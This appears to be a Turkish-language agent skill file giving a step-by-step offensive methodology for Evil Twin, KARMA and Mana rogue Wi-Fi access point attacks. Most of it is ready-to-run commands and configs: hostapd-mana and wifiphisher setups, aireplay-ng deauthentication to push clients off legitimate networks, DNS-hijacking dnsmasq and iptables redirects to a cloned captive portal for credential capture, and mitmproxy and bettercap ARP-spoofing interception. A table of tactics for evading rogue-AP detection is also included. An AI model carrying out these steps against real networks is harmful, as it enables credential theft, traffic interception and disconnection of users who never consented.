---
name: offensive-evil-twin
description: "Sahte İkiz (Evil Twin) / KARMA / Mana erişim noktası metodolojisi — hostapd-mana / wifiphisher / airgeddon ile sahte AP kurulumu, KARMA evrensel prob yanıtı, Mana istemci bazlı seçici prob yanıtı, sahte giriş ekranı (captive portal), deauth odaklı istemci yönlendirme, PNL sızıntı analizi ile MAC rastgeleleştirmesini aşma, bağlantı sonrası MITM (DNS, ARP, şeffaf proxy), portal/web/SMB kimlik bilgisi yakalama ve tespit atlatma taktikleri. İstemci cihazları saldırgan kontrolündeki AP'ye bağlamak, trafiği izlemek veya kimlik bilgilerini yakalamak için kullanılır."
---

# Sahte İkiz (Evil Twin) / KARMA / Mana

Meşru hedefe benzeyen (veya sinyali daha cazip olan) bir Erişim Noktası (AP) kurularak istemcilerin bağlanması sağlanır. İstemci bağlandığında saldırgan varsayılan ağ geçidi (gateway) haline gelir ve tüm trafiği denetleyebilir. Klasik "havaalanı sahte Wi-Fi" saldırı modelinin kurumsal güvenlik denetimlerine uyarlanmış halidir.

## Hızlı İş Akışı

1. İstemcilerin aradığı hedef ESSID'leri (PNL — Tercih Edilen Ağ Listesi) keşfedin
2. Eşleşen ESSID'leri yayan sahte bir AP kurun
3. (İsteğe bağlı) İstemcileri meşru AP'den koparıp kendi AP'nize çekmek için deauth uygulayın
4. Karşılama portalı (captive portal) veya şeffaf MITM hattını başlatın
5. Kimlik bilgilerini yakalayın, oturumları veya telemetriyi analiz edin

---

## Saldırı Varyantları

| Varyant | Çalışma Mantığı | Kullanım Alanı |
|---|---|---|
| **Evil Twin** | Meşru AP ile aynı ESSID + BSSID | Açık veya PSK parolası bilinen ağlar (misafir Wi-Fi, kafe) |
| **KARMA** | Her probe isteğine "evet" yanıtı verir | Geniş PNL listesine sahip eski istemciler |
| **Mana** | İstemci başına gelen problara seçici yanıt verir | KARMA korumalı modern MAC rastgeleleştirme savunmaları |
| **Known Beacons** | Bilinen yaygın ESSID listesini sürekli yayınlar | Prob paketlerini görmeden istemcileri çekme |
| **Captive Portal** | Bağlantıda zorunlu oturum açma sayfası açar | Kimlik avı ve kimlik bilgisi toplama simülasyonları |

## Açık / PSK Parolası Bilinen Sahte İkiz (Evil Twin)

Parola bilindiğinde veya daha önce kırıldığında uygulanır:

```bash
# wifiphisher — hazır portal şablonları içeren otomatik araç
sudo wifiphisher --essid CorpWiFi --noextensions --force-hostapd

# airgeddon (etkileşimli menü)
sudo airgeddon
# → Evil Twin attacks menu → Captive Portal

# Manuel: hostapd + dnsmasq + iptables yönlendirmesi
cat > /tmp/hostapd.conf <<EOF
interface=wlan0
driver=nl80211
ssid=CorpWiFi
hw_mode=g
channel=6
auth_algs=1
wpa=2
wpa_passphrase=KnownPSK
wpa_key_mgmt=WPA-PSK
rsn_pairwise=CCMP
EOF
sudo hostapd /tmp/hostapd.conf &

# dnsmasq ile DHCP/DNS dağıtımı
cat > /tmp/dnsmasq.conf <<EOF
interface=wlan0
dhcp-range=10.10.10.10,10.10.10.50,12h
dhcp-option=3,10.10.10.1
dhcp-option=6,10.10.10.1
address=/#/10.10.10.1   # tüm DNS sorgularını saldırgan IP'sine yönlendir
EOF
sudo dnsmasq -C /tmp/dnsmasq.conf -d
```

## KARMA — Evrensel Prob Yanıtı

```bash
# KARMA modunda hostapd-mana (mana_mode=1)
cat > /tmp/karma.conf <<EOF
interface=wlan0
ssid=KARMA
hw_mode=g
channel=6
mana_loud=1
mana_macacl=0
EOF
sudo hostapd-mana /tmp/karma.conf
```

Modern istemciler rastgele MAC adresleri ve rastgele PNL yayınladığı için KARMA'nın her şeye evet demesi istenmeyen propları tetikleyebilir. Daha seçici olan Mana modu tercih edilir.

## Mana — İstemci Başına Seçici Yanıt

```bash
# hostapd-mana
cat > /tmp/mana.conf <<EOF
interface=wlan0
ssid=Free-WiFi
hw_mode=g
channel=6
mana_mode=1
mana_macacl=0
mana_outfile=/tmp/mana.log
EOF
sudo hostapd-mana /tmp/mana.conf
```

Mana, `MAC → ESSID-prob-listesi` eşleşmesini takip eder. Cihaz bağlandığında, gözlemlenen prob listesinden gerçekçi bir ESSID seçer ve tutarlı yanıt verir. Bu sayede KARMA'yı tespit eden istemci filtrelerini aşar.

## Bilinen İşaretçiler (Known Beacons) Saldırısı

```bash
# eaphammer ile yaygın ESSID listesini yayınlama
eaphammer --essid-file likely_essids.txt --hostile-portal
# likely_essids.txt: havaalanı, otel, kafe ve varsayılan ofis isimleri
```

Cihazların PNL geçmişinde bu isimler varsa kendiliğinden bağlanırlar. İstemcilerin pasif kalıp prob yayınlamadığı durumlarda etkilidir.

## Deauth ile İstemci Yönlendirme

İstemcileri meşru AP'den düşürüp sahte ikize zorlamak:

```bash
# Farklı bir kablosuz arayüzde (veya dinleme modunda)
sudo aireplay-ng --deauth 10 -a <legitimate-BSSID> wlan0_mon2
```

Sizin sahte AP'nizin sinyal gücü (RSSI) daha yüksekse veya kurbana daha yakınsanız, istemci yeniden bağlanırken doğrudan sahte AP'yi seçer. (PMF korumalı ağlar için bkz. `offensive-deauth-disassoc`).

## Sahte Giriş Ekranı (Captive Portal)

```bash
# Özel Flask + iptables yönlendirmesi
iptables -t nat -A PREROUTING -i wlan0 -p tcp --dport 80 -j DNAT --to-destination 10.10.10.1:8080
iptables -t nat -A POSTROUTING -j MASQUERADE
python3 -m flask run --host=10.10.10.1 --port=8080
```

Hedef kurumsal ağın gerçek karşılama sayfasının HTML/CSS yapısı birebir klonlanmalıdır; kullanıcılar adres çubuğundaki detayları nadiren inceler.

## Bağlantı Sonrası MITM (Post-Association)

İstemci bağlandıktan ve siz varsayılan ağ geçidi olduktan sonra:

```bash
# Şeffaf TLS MITM
mitmproxy --mode transparent --showhost --ssl-insecure

# Bettercap tam saldırı hattı (sniff, ARP, DNS yönlendirme)
sudo bettercap -iface wlan0 -eval "set arp.spoof.targets *; arp.spoof on; net.sniff on; http.proxy on"
```

Modern HTTPS ve sertifika sabitleme (certificate pinning) TLS trafiğini korur. Ancak şu alanlar savunmasız kalabilir:
- Karşılama portalındaki şifresiz HTTP akışları
- Sertifika doğrulaması zayıf mobil uygulamalar (`offensive-mobile`)
- Düz metin HTTP kullanan eski IoT veya yönetim panelleri
- DNS yönlendirmesi (pinning olmayan servislerin sahte IP'ye çekilmesi)

## MAC Rastgeleleştirmesini Aşma

iOS, Android ve Windows 11 MAC adreslerini ağ bazında rastgeleleştirir. Ancak şu alanlardan sabit cihaz parmak izi sızabilir:
- Ağ bazında tutarlı MAC (aynı SSID için zaman içinde aynı MAC kullanılır)
- Prob paketlerinin sıra numaraları (sequence numbers)
- 802.11 Bilgi Elemanları (IE) sırası (üretici donanım parmak izi)

```bash
# Cihaz parmak izini çıkarmak için propları kümeleme
hcxdumptool -i wlan0mon --enable_status=15 --rds=2
```

## Tespit ve Savunma Değerlendirmeleri

| Savunma Sinyali | Saldırganın Azaltma Yöntemi |
|---|---|
| Sahte AP Tespiti (WIPS beyaz listesinde olmayan BSSID) | Gerçek BSSID'yi klonlama + kendi AP duyurularını sınırlandırma |
| KARMA Deseni (Tek AP'nin birçok ESSID'ye yanıt vermesi) | Mana modunu kullanma |
| RSSI Farkı (Sahte AP'nin aniden çok güçlü görünmesi) | Uzaktan çalışma, iletim gücünü (TX power) düşürme |
| Beacon Zamanlama Uyumsuzluğu | Gerçek AP'nin beacon aralığını ve IE sırasını eşleme |

## Doğrulama Kontrol Listesi

```bash
# 1. Keşif — hedef ESSID ve istemcileri pasif olarak izleyin
sudo airodump-ng wlan0mon -w probes

# 2. Ortama göre modu seçin
#    - PSK biliniyorsa: sahte BSSID + eşleşen PSK + hedefli deauth
#    - Açık ağlar: klasik sahte ikiz veya KARMA
#    - Karışık cihaz popülasyonu: Mana

# 3. Sahte AP'yi başlatın
sudo hostapd-mana /tmp/mana.conf
sudo dnsmasq -C /tmp/dnsmasq.conf

# 4. Karşılama portalı / MITM hattını kurun
mitmproxy --mode transparent --showhost --ssl-insecure

# 5. Gerekirse istemcileri meşru AP'den düşürmek için deauth uygulayın
```

---

## Temel Referanslar

- hostapd-mana: github.com/sensepost/hostapd-mana
- wifiphisher: wifiphisher.org
- airgeddon: github.com/v1s1t0r1sh3r3/airgeddon
- KARMA / Mana DEF CON sunumları (SensePost araştırmaları)
- Kaynak: https://github.com/SnailSploit/offensive-checklist/blob/main/wireless.md
